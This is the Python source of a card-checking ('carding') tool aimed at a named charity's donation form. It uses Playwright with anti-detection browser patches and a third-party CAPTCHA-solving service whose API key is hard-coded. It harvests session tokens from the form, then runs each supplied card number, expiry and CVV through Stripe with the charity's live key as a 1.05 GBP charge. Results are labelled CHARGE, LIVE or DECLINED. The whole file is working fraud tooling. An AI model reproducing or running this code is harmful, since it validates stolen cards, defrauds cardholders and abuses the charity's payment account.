#!/usr/bin/env python3
# beacon_checker.py — Beacon Forms (National Emergencies Trust) Checker
# Auto session builder (Playwright + Nyxor) + Stripe tokenize + charge

import os
import re
import json
import time
import base64
import random
import string
import asyncio
import httpx
from datetime import datetime

# ═══════════════════ CONFIG ═══════════════════
BEACON_FORM_URL = "https://nationalemergenciestrust.beaconforms.com/"
BEACON_PORTAL_URL = (
    "https://portal.beaconproducts.co.uk/v1/account/"
    "nationalemergenciestrust/form/07894983"
)
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"
STRIPE_PK = "pk_live_czbC8jKqHp2qvIxkSl5I115X"
STRIPE_ACCT = "acct_1IJ40mLBfGBUI6Mo"

NYXOR_BASE = "https://solver.nyxor.shop"
NYXOR_KEY = "nyx_l3WKbEHYW1GQSvSt6ty6yx0B2k29_a980bfac8816"

SESSION_FILE = "beacon_session.json"

# ثوابت الفورم (من الـ JWT)
FORM_ID = 34672
ACCOUNT_ID = 26144
GATEWAY_ID = 1783

# بيانات الفورم الافتراضية
DEFAULT_PERSON = {
    "name": {"first": "Wafa", "last": "Bro"},
    "emails": [{"email": "wafabro9870@gmail.com"}],
    "address": [{
        "country_code": "US",
        "country": "United States of America",
        "address_line_one": "W45",
        "address_line_two": "W46",
        "address_line_three": "W56",
        "city": "Carifnia ",
        "postal_code": "90011",
        "region": "CA",
    }],
    "contact_preferences": ["Do not contact"],
}
DEFAULT_DONATION = {
    "amount": {"value": 1.05, "currency": "GBP"},
    "covered_fee_amount": {"value": 0.05, "currency": "GBP"},
    "payment_method": ["Card"],
}

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False


# ═══════════════════ NYXOR SOLVER ═══════════════════
async def nyxor_solve(service: str, **data) -> dict:
    """حل captcha عبر Nyxor. service: hcaptcha / turnstile / recaptchav2 ..."""
    headers = {"x-api-key": NYXOR_KEY, "content-type": "application/json"}
    async with httpx.AsyncClient(timeout=60) as client:
        r = await client.post(f"{NYXOR_BASE}/{service}", json=data, headers=headers)
        if r.status_code != 200:
            return {"error": f"nyxor_http_{r.status_code}", "body": r.text[:200]}
        task_id = r.json().get("task_id")
        if not task_id:
            return {"error": "nyxor_no_task_id", "body": r.text[:200]}
        for _ in range(60):  # 60 × 3s = 3 دقائق max
            await asyncio.sleep(3)
            res = await client.get(f"{NYXOR_BASE}/result/{task_id}", headers=headers)
            if res.status_code == 202:
                continue
            if res.status_code == 200:
                return res.json()
            return {"error": f"nyxor_result_http_{res.status_code}", "body": res.text[:200]}
    return {"error": "nyxor_timeout"}


# ═══════════════════ SESSION CLASS ═══════════════════
class BeaconSession:
    """جلسة واحدة: JWT + submission_id + hcaptcha_token + fingerprint."""

    def __init__(self, jwt: str, submission_id: str, hcaptcha_token: str,
                 fingerprint: str, person: dict = None, donation: dict = None,
                 gateway_id: int = GATEWAY_ID):
        self.jwt = jwt
        self.submission_id = submission_id
        self.hcaptcha_token = hcaptcha_token
        self.fingerprint = fingerprint
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION
        self.gateway_id = gateway_id
        self.jwt_iat = None
        self.jwt_exp = None
        self.captcha_ts = time.time()
        self._parse_jwt()

    def _parse_jwt(self):
        try:
            payload = self.jwt.split(".")[1]
            payload += "=" * (-len(payload) % 4)
            d = json.loads(base64.urlsafe_b64decode(payload))
            self.jwt_iat = d.get("iat")
            self.jwt_exp = d.get("exp")
        except Exception:
            pass

    def jwt_valid(self) -> bool:
        if not self.jwt_exp:
            return False
        return time.time() < self.jwt_exp - 60

    def captcha_valid(self, max_age=280) -> bool:
        """hcaptcha_token عمره ~5 دقايق (300s) — نخصم هامش."""
        return (time.time() - self.captcha_ts) < max_age

    def to_dict(self) -> dict:
        return {
            "jwt": self.jwt,
            "submission_id": self.submission_id,
            "hcaptcha_token": self.hcaptcha_token,
            "fingerprint": self.fingerprint,
            "person": self.person,
            "donation": self.donation,
            "gateway_id": self.gateway_id,
            "jwt_iat": self.jwt_iat,
            "jwt_exp": self.jwt_exp,
            "captcha_ts": self.captcha_ts,
        }

    @classmethod
    def from_dict(cls, d: dict) -> "BeaconSession":
        s = cls(
            jwt=d["jwt"],
            submission_id=d["submission_id"],
            hcaptcha_token=d["hcaptcha_token"],
            fingerprint=d["fingerprint"],
            person=d.get("person", DEFAULT_PERSON),
            donation=d.get("donation", DEFAULT_DONATION),
            gateway_id=d.get("gateway_id", GATEWAY_ID),
        )
        s.jwt_iat = d.get("jwt_iat")
        s.jwt_exp = d.get("jwt_exp")
        s.captcha_ts = d.get("captcha_ts", time.time())
        return s


# ═══════════════════ CLASSIFY ═══════════════════
def classify_beacon(status_code: int, body_text: str) -> dict:
    low = (body_text or "").lower()
    try:
        j = json.loads(body_text)
    except Exception:
        j = {}

    # نجاح charge
    if j.get("success") or j.get("charge_id") or '"status":"succeeded"' in low:
        return {"status": "CHARGE", "message": "CHARGE 1.05 GBP", "raw": body_text[:300]}
    # live card
    if "insufficient" in low:
        return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS", "raw": body_text[:300]}
    # 3DS
    if any(k in low for k in ["3ds", "authentication_required", "requires_action", "challenge"]):
        return {"status": "OTP_REQUIRED", "message": "3DS_REQUIRED", "raw": body_text[:300]}
    # declined
    if any(k in low for k in ["declined", "do not honor", "card_declined", "generic_decline"]):
        return {"status": "DECLINED", "message": "DECLINED", "raw": body_text[:300]}
    return {"status": "ERROR", "message": (body_text or f"HTTP {status_code}")[:200], "raw": body_text[:300]}


# ═══════════════════ CHECKER ═══════════════════
class BeaconChecker:
    """tokenize + charge باستخدام Session."""

    def __init__(self, session: BeaconSession, proxy: str = None):
        self.session = session
        self.client = httpx.Client(timeout=40, headers={
            "user-agent": (
                "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
            ),
        })
        self.proxy = proxy

    def _tokenize_stripe(self, card_number: str, exp_month: str, exp_year: str, cvv: str):
        addr = self.session.person["address"][0]
        name = self.session.person["name"]
        data = {
            "type": "card",
            "billing_details[name]": f'{name["first"]} {name["last"]}',
            "billing_details[address][line1]": addr["address_line_one"],
            "billing_details[address][line2]": addr.get("address_line_two", ""),
            "billing_details[address][city]": addr["city"].strip(),
            "billing_details[address][postal_code]": addr["postal_code"],
            "billing_details[address][country]": addr["country_code"],
            "card[number]": card_number,
            "card[cvc]": cvv,
            "card[exp_month]": str(int(exp_month)),
            "card[exp_year]": str(exp_year),
            "payment_user_agent": "stripe.js/39f32da95d; stripe-js-v3/39f32da95d; split-card-element",
            "referrer": "https://nationalemergenciestrust.beaconforms.com",
            "key": STRIPE_PK,
            "_stripe_account": STRIPE_ACCT,
            "radar_options[hcaptcha_token]": self.session.hcaptcha_token,
        }
        try:
            r = self.client.post(STRIPE_PM_URL, data=data)
            if r.status_code == 200:
                j = r.json()
                return j.get("id"), None
            return None, f"HTTP {r.status_code}: {r.text[:200]}"
        except Exception as e:
            return None, str(e)[:200]

    def _post_charge(self, pm_id: str):
        body = {
            "charge_details": {
                "provider": "stripe",
                "payment_gateway_id": self.session.gateway_id,
                "payment_method_id": pm_id,
            },
            "id": self.session.submission_id,
            "token": self.session.jwt,
            "person": self.session.person,
            "donation_payment": self.session.donation,
            "donation_subscription": None,
            "hcaptcha_token": self.session.hcaptcha_token,
            "is_embedded_form": False,
            "fingerprint": self.session.fingerprint,
        }
        headers = {
            "content-type": "application/json",
            "accept": "application/json, text/plain, */*",
            "origin": "https://nationalemergenciestrust.beaconforms.com",
            "referer": "https://nationalemergenciestrust.beaconforms.com/",
            "user-agent": self.client.headers.get("user-agent", ""),
        }
        try:
            r = self.client.post(BEACON_PORTAL_URL, json=body, headers=headers)
            return r.status_code, r.text
        except Exception as e:
            return 0, str(e)[:200]

    def check_card(self, card_input: str) -> dict:
        """card_input: num|mm|yy|cvv"""
        parts = card_input.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"status": "ERROR", "message": "INVALID_FORMAT", "card": card_input}
        cc, mm, yy, cvv = (p.strip() for p in parts[:4])
        if len(yy) == 2:
            yy = "20" + yy

        t0 = time.time()
        if not self.session.jwt_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_JWT", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}
        if not self.session.captcha_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_CAPTCHA", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}

        pm, err = self._tokenize_stripe(cc, mm, yy, cvv)
        if not pm:
            return {"status": "ERROR", "message": f"TOKENIZE_FAIL: {err}", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}

        sc, body = self._post_charge(pm)
        result = classify_beacon(sc, body)
        result["card"] = card_input
        result["elapsed"] = round(time.time() - t0, 2)
        result["pm_id"] = pm
        return result


# ═══════════════════ SESSION BUILDER ═══════════════════
class BeaconSessionBuilder:
    """
    Playwright flow:
      1. افتح form
      2. املأ الاسم/الإيميل/المبلغ/العنوان
      3. املأ الكارت (Stripe iframe)
      4. لو hCaptcha ظهر → Nyxor يحل → inject
      5. اضغط Submit
      6. capture /portal POST → JWT + submission_id + hcaptcha_token + fingerprint
    """

    def __init__(self, debug=False, proxy=None, headless=True,
                 person=None, donation=None):
        self.debug = debug
        self.proxy = proxy
        self.headless = headless
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION

    def _log(self, m):
        if self.debug:
            print(f"[BEACON-BUILD] {m}", flush=True)

    async def build(self, dummy_card: str = "4000000000000002|12|30|123") -> BeaconSession:
        """
        dummy_card: كارت هيتـ submit بيه عشان الـ /portal request يطلع.
        لازم يكون كارت صالح في الشكل عشان Stripe tokenize يعدي.
        الـ Beacon هيـ reject الـ charge (declined/insufficient) — ده طبيعي.
        """
        if not HAS_PLAYWRIGHT:
            raise RuntimeError("playwright not installed")

        captured = {
            "jwt": None,
            "submission_id": None,
            "hcaptcha_token": None,
            "fingerprint": None,
        }
        sitekey_hcaptcha = None

        async with async_playwright() as pw:
            launch_args = [
                "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                "--disable-gpu", "--disable-blink-features=AutomationControlled",
                "--window-size=430,932",
            ]
            proxy_cfg = None
            if self.proxy:
                launch_args.append(f"--proxy-server={self.proxy}")
                proxy_cfg = {"server": self.proxy}

            browser = await pw.chromium.launch(headless=self.headless, args=launch_args)
            try:
                ctx_kwargs = dict(
                    user_agent=(
                        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
                    ),
                    viewport={"width": 430, "height": 932},
                    locale="en-US",
                    timezone_id="America/New_York",
                    is_mobile=True,
                    has_touch=True,
                    device_scale_factor=2,
                )
                if proxy_cfg:
                    ctx_kwargs["proxy"] = proxy_cfg
                ctx = await browser.new_context(**ctx_kwargs)
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                """)
                page = await ctx.new_page()

                async def on_request(req):
                    nonlocal sitekey_hcaptcha
                    url = req.url
                    # capture /portal POST
                    if "portal.beaconproducts.co.uk" in url and "/form/" in url and req.method == "POST":
                        try:
                            pd = req.post_data
                            if pd:
                                j = json.loads(pd)
                                captured["jwt"] = j.get("token")
                                captured["submission_id"] = j.get("id")
                                captured["hcaptcha_token"] = j.get("hcaptcha_token")
                                captured["fingerprint"] = j.get("fingerprint")
                                self._log(f"captured portal POST: sub={captured['submission_id']}")
                        except Exception as e:
                            self._log(f"portal parse err: {e}")
                    # capture hCaptcha sitekey من URL/HTML
                    if "hcaptcha.com" in url and "sitekey=" in url and not sitekey_hcaptcha:
                        m = re.search(r"sitekey=([a-f0-9-]{36})", url)
                        if m:
                            sitekey_hcaptcha = m.group(1)
                            self._log(f"captured hcaptcha sitekey: {sitekey_hcaptcha}")

                page.on("request", on_request)

                await page.goto(BEACON_FORM_URL, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(4000)
                self._log("form loaded")

                # ── املأ الاسم والإيميل ──
                first = self.person["name"]["first"]
                last = self.person["name"]["last"]
                email = self.person["emails"][0]["email"]

                async def fill_sel(selectors, value):
                    for sel in selectors:
                        try:
                            loc = page.locator(sel).first
                            if await loc.count() > 0 and await loc.is_visible():
                                await loc.click()
                                await page.wait_for_timeout(150)
                                await loc.fill("")
                                await loc.type(value, delay=25)
                                return True
                        except Exception:
                            continue
                    return False

                await fill_sel(['input[name="first_name"]', 'input[placeholder*="First" i]',
                                'input[id*="first" i]'], first)
                await fill_sel(['input[name="last_name"]', 'input[placeholder*="Last" i]',
                                'input[id*="last" i]'], last)
                await fill_sel(['input[type="email"]', 'input[name="email"]',
                                'input[placeholder*="email" i]'], email)
                self._log("name/email filled")

                # ── المبلغ ──
                for sel in ['input[type="number"]', 'input[name*="amount" i]',
                            'input[id*="amount" i]', 'input[placeholder*="amount" i]']:
                    try:
                        loc = page.locator(sel).first
                        if await loc.count() > 0 and await loc.is_visible():
                            await loc.click()
                            await loc.fill("")
                            await loc.type("1", delay=60)
                            await page.wait_for_timeout(500)
                            break
                    except Exception:
                        continue
                self._log("amount filled")

                # ── Cover fees checkbox ──
                try:
                    cb = page.locator('label:has-text("cover the cost"), label:has-text("5%")').first
                    if await cb.count() > 0:
                        await cb.click()
                        await page.wait_for_timeout(400)
                except Exception:
                    pass

                # ── Continue / Next إذا وجد ──
                for sel in ['button:has-text("Continue")', 'button:has-text("Next")',
                            'button[type="submit"]:has-text("Continue")']:
                    try:
                        btn = page.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=5000)
                            await page.wait_for_timeout(2500)
                            break
                    except Exception:
                        continue
                self._log("continued to next step")

                # ── العنوان ──
                addr = self.person["address"][0]
                await fill_sel(['input[name="address_line_one"]', 'input[name="address1"]',
                                'input[placeholder*="Address" i]'], addr["address_line_one"])
                await fill_sel(['input[name="address_line_two"]', 'input[name="address2"]'],
                               addr.get("address_line_two", ""))
                await fill_sel(['input[name="city"]', 'input[placeholder*="City" i]'], addr["city"].strip())
                await fill_sel(['input[name="postal_code"]', 'input[name="zip"]',
                                'input[placeholder*="Post" i]', 'input[placeholder*="Zip" i]'],
                               addr["postal_code"])

                # State dropdown
                for sel in ['select[name="region"]', 'select[name="state"]',
                            'select[id*="state" i]', 'select[id*="region" i]']:
                    try:
                        s = page.locator(sel).first
                        if await s.count() > 0:
                            await s.select_option(addr["region"], timeout=3000)
                            break
                    except Exception:
                        continue

                # Country dropdown
                for sel in ['select[name="country_code"]', 'select[name="country"]',
                            'select[id*="country" i]']:
                    try:
                        s = page.locator(sel).first
                        if await s.count() > 0:
                            await s.select_option("US", timeout=3000)
                            break
                    except Exception:
                        continue
                self._log("address filled")

                # ── Do not contact radio ──
                try:
                    dc = page.locator('label:has-text("Do not contact")').first
                    if await dc.count() > 0:
                        await dc.click()
                except Exception:
                    pass

                # ── Continue للخطوة اللي فيها الكارت ──
                for sel in ['button:has-text("Continue")', 'button:has-text("Next")']:
                    try:
                        btn = page.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=5000)
                            await page.wait_for_timeout(2500)
                            break
                    except Exception:
                        continue

                # ── Stripe Elements iframe ──
                card_frame = None
                for _ in range(40):
                    for f in page.frames:
                        fu = f.url or ""
                        if "js.stripe.com" in fu and ("elements-inner" in fu or "card" in fu):
                            card_frame = f
                            break
                    if card_frame:
                        break
                    await page.wait_for_timeout(500)
                if not card_frame:
                    # fallback: أول iframe فيه stripe
                    for f in page.frames:
                        if "js.stripe.com" in (f.url or ""):
                            card_frame = f
                            break

                if card_frame:
                    self._log("stripe iframe found")
                    dummy_parts = dummy_card.split("|")
                    cc, mm, yy, cvv = dummy_parts[0], dummy_parts[1], dummy_parts[2][-2:], dummy_parts[3]

                    async def type_in(selectors, value):
                        for sel in selectors:
                            try:
                                loc = card_frame.locator(sel).first
                                if await loc.count() > 0:
                                    await loc.click()
                                    await page.wait_for_timeout(200)
                                    await page.keyboard.press("Control+A")
                                    await page.keyboard.press("Delete")
                                    await page.keyboard.type(value, delay=60)
                                    await page.keyboard.press("Tab")
                                    await page.wait_for_timeout(300)
                                    return True
                            except Exception:
                                continue
                        return False

                    await type_in(['input[name="cardnumber"]', '#cardNumber',
                                   'input[autocomplete="cc-number"]'], cc)
                    await type_in(['input[name="exp-date"]', '#expirationDate',
                                   'input[autocomplete="cc-exp"]'], f"{mm}/{yy}")
                    await type_in(['input[name="cvc"]', '#cvv',
                                   'input[autocomplete="cc-csc"]'], cvv)
                    self._log("dummy card typed")

                # ── hCaptcha: لو ظهر visible → Nyxor ──
                try:
                    hc_iframe = page.locator('iframe[src*="hcaptcha.com"]').first
                    if await hc_iframe.count() > 0 and await hc_iframe.is_visible():
                        self._log("visible hCaptcha detected → solving via Nyxor")
                        # sitekey من URL أو HTML
                        if not sitekey_hcaptcha:
                            html = await page.content()
                            m = re.search(r'data-sitekey="([a-f0-9-]{36})"', html)
                            if m:
                                sitekey_hcaptcha = m.group(1)
                        if sitekey_hcaptcha:
                            res = await nyxor_solve("hcaptcha",
                                                    url=BEACON_FORM_URL,
                                                    sitekey=sitekey_hcaptcha)
                            token = res.get("token")
                            if token:
                                self._log(f"hcaptcha solved len={len(token)}")
                                # حقن التوكن في textarea
                                await page.evaluate("""(tok) => {
                                    const ta = document.querySelector('textarea[name="h-captcha-response"]')
                                            || document.querySelector('textarea[name="g-recaptcha-response"]');
                                    if (ta) { ta.value = tok; ta.dispatchEvent(new Event('change', {bubbles:true})); }
                                    // بعض الصفحات بتستخدم callback
                                    if (window.hcaptcha && window.hcaptcha.getResponse === undefined) {}
                                }""", token)
                                await page.wait_for_timeout(1000)
                except Exception as e:
                    self._log(f"hcaptcha step err: {e}")

                # ── Submit ──
                for sel in ['button[type="submit"]', 'button:has-text("Donate")',
                            'button:has-text("Submit")', 'button:has-text("Complete")']:
                    try:
                        btn = page.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000)
                            self._log(f"clicked submit: {sel}")
                            break
                    except Exception:
                        continue

                # ── استنى /portal request يظهر ──
                for _ in range(40):
                    await page.wait_for_timeout(500)
                    if captured["jwt"] and captured["submission_id"]:
                        break

                if not captured["jwt"]:
                    # محاولة tani: ندوس submit تاني
                    self._log("no /portal yet — retry submit")
                    for sel in ['button[type="submit"]', 'button:has-text("Donate")']:
                        try:
                            btn = page.locator(sel).first
                            if await btn.count() > 0 and await btn.is_enabled():
                                await btn.click(timeout=10000)
                                break
                        except Exception:
                            continue
                    for _ in range(30):
                        await page.wait_for_timeout(500)
                        if captured["jwt"]:
                            break

            finally:
                try:
                    await browser.close()
                except Exception:
                    pass

        if not captured["jwt"]:
            raise RuntimeError("Beacon session build failed: no /portal request captured")

        session = BeaconSession(
            jwt=captured["jwt"],
            submission_id=captured["submission_id"],
            hcaptcha_token=captured["hcaptcha_token"],
            fingerprint=captured["fingerprint"],
            person=self.person,
            donation=self.donation,
        )
        self._log(f"session built: sub={session.submission_id}, exp={session.jwt_exp}")
        return session


# ═══════════════════ SESSION MANAGER ═══════════════════
class SessionManager:
    """يحفظ/يلوّد session في beacon_session.json."""

    def __init__(self, session_file=SESSION_FILE, debug=False, proxy=None):
        self.file = session_file
        self.debug = debug
        self.proxy = proxy
        self.session: BeaconSession | None = None
        self._load()

    def _load(self):
        if os.path.exists(self.file):
            try:
                d = json.load(open(self.file))
                s = BeaconSession.from_dict(d)
                if s.jwt_valid() and s.captcha_valid():
                    self.session = s
            except Exception:
                pass

    def _save(self):
        if self.session:
            with open(self.file, "w") as f:
                json.dump(self.session.to_dict(), f, indent=2)

    def is_valid(self) -> bool:
        return bool(self.session and self.session.jwt_valid() and self.session.captcha_valid())

    async def ensure(self, force_rebuild=False) -> BeaconSession:
        if not force_rebuild and self.is_valid():
            return self.session
        builder = BeaconSessionBuilder(debug=self.debug, proxy=self.proxy)
        self.session = await builder.build()
        self._save()
        return self.session

    def invalidate(self):
        self.session = None


# ═══════════════════ TOP-LEVEL API ═══════════════════
async def beacon_check_card(card_input: str, manager: SessionManager,
                            proxy: str = None) -> dict:
    """
    API بسيط: يضمن session صالحة، وبعدين يعمل check.
    بيرجع dict {status, message, card, elapsed, ...}.
    """
    try:
        session = await manager.ensure()
    except Exception as e:
        return {"status": "ERROR", "message": f"SESSION_BUILD_FAIL: {e}",
                "card": card_input, "elapsed": 0}

    checker = BeaconChecker(session, proxy=proxy)
    result = checker.check_card(card_input)

    # لو الجلسة انتهت خلال الـ check، rebuild وحاول تاني مرة واحدة
    if result.get("message") in ("SESSION_EXPIRED_JWT", "SESSION_EXPIRED_CAPTCHA"):
        manager.invalidate()
        try:
            session = await manager.ensure(force_rebuild=True)
            checker = BeaconChecker(session, proxy=proxy)
            result = checker.check_card(card_input)
        except Exception as e:
            return {"status": "ERROR", "message": f"SESSION_REBUILD_FAIL: {e}",
                    "card": card_input, "elapsed": 0}

    return result


# ═══════════════════ CLI (تجربة سريعة) ═══════════════════
async def _cli():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--card", help="num|mm|yy|cvv للفحص")
    ap.add_argument("--build", action="store_true", help="ابني session جديدة فقط")
    ap.add_argument("--debug", action="store_true")
    ap.add_argument("--proxy", default=None)
    args = ap.parse_args()

    mgr = SessionManager(debug=args.debug, proxy=args.proxy)

    if args.build:
        print("[J] building session...")
        s = await mgr.ensure(force_rebuild=True)
        print(f"[J] session OK: submission_id={s.submission_id}, jwt_exp={s.jwt_exp}")
        return

    if args.card:
        print(f"[J] checking {args.card} ...")
        r = await beacon_check_card(args.card, mgr, proxy=args.proxy)
        print(json.dumps(r, indent=2, ensure_ascii=False))
        return

    print("[J] use --build or --card")


if __name__ == "__main__":
    asyncio.run(_cli())
